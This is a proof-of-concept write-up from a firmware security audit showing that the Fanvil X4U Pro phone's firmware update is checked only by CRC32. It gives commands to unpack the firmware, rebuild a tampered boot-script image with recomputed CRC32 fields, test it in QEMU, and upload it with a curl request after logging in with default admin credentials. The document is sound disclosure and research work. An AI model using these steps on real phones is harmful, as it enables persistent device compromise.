# B15-17 PoC — Fanvil X4U Pro, firmware 2.12.26.4: unsigned firmware update (integrity = CRC32 only)

Everything below was run on the analysis server against unpacked files and QEMU; no real device was contacted. Paths are relative
to the report directory; scratch work belongs in `_work/` (deleted at the end).

## 1. Unpack (read-only on the firmware)

```sh
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
FW=~/FirmwareUpdateAudit/downloads/batch_15/fanvil/x4upro-fanvil-release-ff01-6903-2.12.26.4-krnlvUT2026-09-18-17.00.57.z
mkdir -p _work/x
unsquashfs -no-progress -p 4 -o 2404564  -d _work/x/rootfs   "$FW"   # -> /          (lib/libota.so, usr/sbin/XGUI, webroot/)
unsquashfs -no-progress -p 4 -o 23720148 -d _work/x/config   "$FW"   # -> /config
unsquashfs -no-progress -p 4 -o 30773780 -d _work/x/customer "$FW"   # -> /customer  (boot scripts, romfs/html_simp web UI)
```

## 2. Static evidence

```sh
llvm-objdump -d --triple=thumbv7-linux-gnueabihf --no-show-raw-insn _work/x/rootfs/lib/libota.so > _work/libota.dis
python3 -I tools/annot.py _work/x/rootfs/lib/libota.so _work/libota.dis > _work/libota.annot     # resolve PC-relative strings
python3 -I tools/showfn.py _work/libota.annot ota_isValidTypeHdr        # 0x5283 magic + CRC32
python3 -I tools/showfn.py _work/libota.annot ota_ProgramBin            # 0x5f71 header CRC32, pwrite, payload CRC32
python3 -I tools/showfn.py _work/libota.annot ota_file_upgrade_from_fp  # 0x682d -> unifirmware 0x655d -> ota_switchSides
python3 -I tools/showfn.py _work/libota.annot 0x655c 0x682d             # packet B handler (uniTypeHdr 0x8ca09112, pid memcmp)
python3 -I craft.py info "$FW"                                           # every stored CRC32 vs. the bytes
python3 -I tools/mkshots_static.py _work . ; python3 -I tools/mkshots_emu.py .   # screenshots (tools/shot/shot.py)
```

## 3. Craft the images

```sh
cp -a _work/x/customer _work/pocfs/customer
# attacker change: marker line at the top of /customer/x_app_init.sh (runs in the vendor boot chain before XGUI)
mksquashfs _work/pocfs/customer _work/customer_poc.squashfs -comp xz -b 131072 -no-xattrs -all-root -noappend -Xdict-size 100%
python3 -I craft.py make "$FW" _work/img _work/customer_poc.squashfs
# _work/img/t1_vendor.z                untouched vendor image
# _work/img/t2_tampered_stale_crc.z    modified, CRC32 fields left as shipped   -> rejected
# _work/img/t3_tampered_restamped.z    same bytes, CRC32 fields recomputed      -> accepted
```
Recorded output: `evidence/craft_info_vendor.txt`, `evidence/craft_make.txt`, `evidence/craft_info_poc.txt`.

## 4. Level 2 — the firmware's own `libota.so` under qemu-arm

```sh
sh build_ota_check.sh _work/x/rootfs _work/ota_check     # clang --target=armv7-linux-gnueabihf -fuse-ld=lld ... -lota (freestanding harness)
sh run_l2.sh _work/x/rootfs $PWD/_work/ota_check _work/img _work/out/l2
```
Recorded output: `evidence/l2_qemu_user/transcript.txt` (exit 0 = accepted, 1 = rejected).

## 5. Level 1 — full-system QEMU (vendor userspace, XGUI web UI)

```sh
bash emu/stage.sh _work/x _work                    # merges the three vendor trees at their mount points + /userdata defaults + /init
python3 -I emu/make_dtb.py $PWD/_work/simplefb.dtb # XGUI exits without /dev/fb0
python3 -I emu/vm_poc.py --cpio $PWD/_work/virt.cpio.gz --dtb $PWD/_work/simplefb.dtb --img $PWD/_work/img --out _work/run/run3
```
`vm_poc.py` boots one VM (QEMU 10.2.1, `-M virt,highmem=off -cpu cortex-a15 -m 512`, hostfwd on 127.0.0.1 only), waits for the
vendor web server, logs in like `logon.htm` does (`GET /key==nonce?now=<ms>` as HTTP/1.1 with the session cookie, then
`POST / encoded=admin:md5(admin:admin:<nonce>`), fetches `/upgrade.htm`, uploads `t3_tampered_restamped.z` as multipart part `System`,
repeats the upload without a cookie, records every request/response plus the serial console, and terminates the VM in a `finally`
block. Recorded output: `evidence/l1_fullsystem_run3/`.

Lab deviations from a real phone: generic 6.1 kernel instead of the vendor 4.9.84; no SPI-NAND, so `libota.so` stops at
`cannot read partition table...` (no flash write, side switch or reboot is emulated); simple-framebuffer DTB node; no vendor file
modified.

## 6. Exploit request (what the vendor upgrade page sends)

```sh
# after logging in (Cookie: auth=<session>):
curl -H 'Expect:' -b 'auth=<session>' -F 'System=@img/t3_tampered_restamped.z;type=application/octet-stream' \
     'http://<phone>/upgrade.htm'
```

## Evidence index

| Path | Content |
|---|---|
| `evidence/l1_fullsystem_run3/` | `argv.txt` (QEMU), `summary.json`, request lines and raw responses of every HTTP step, `console_during_upload.txt`, guest shell snapshots |
| `evidence/l2_qemu_user/transcript.txt` | qemu-arm runs of `ota_check` on t1/t2/t3 |
| `evidence/craft_*.txt`, `evidence/binary_hashes.txt`, `evidence/libota.dynsym.txt` | CRC32 tables, PoC image hashes, hashes of quoted firmware files, libota.so symbol table |
| `evidence/shots/` | sources of the screenshots (annotated listings) |
| `../emulation_evidence/` | earlier independent boot record |
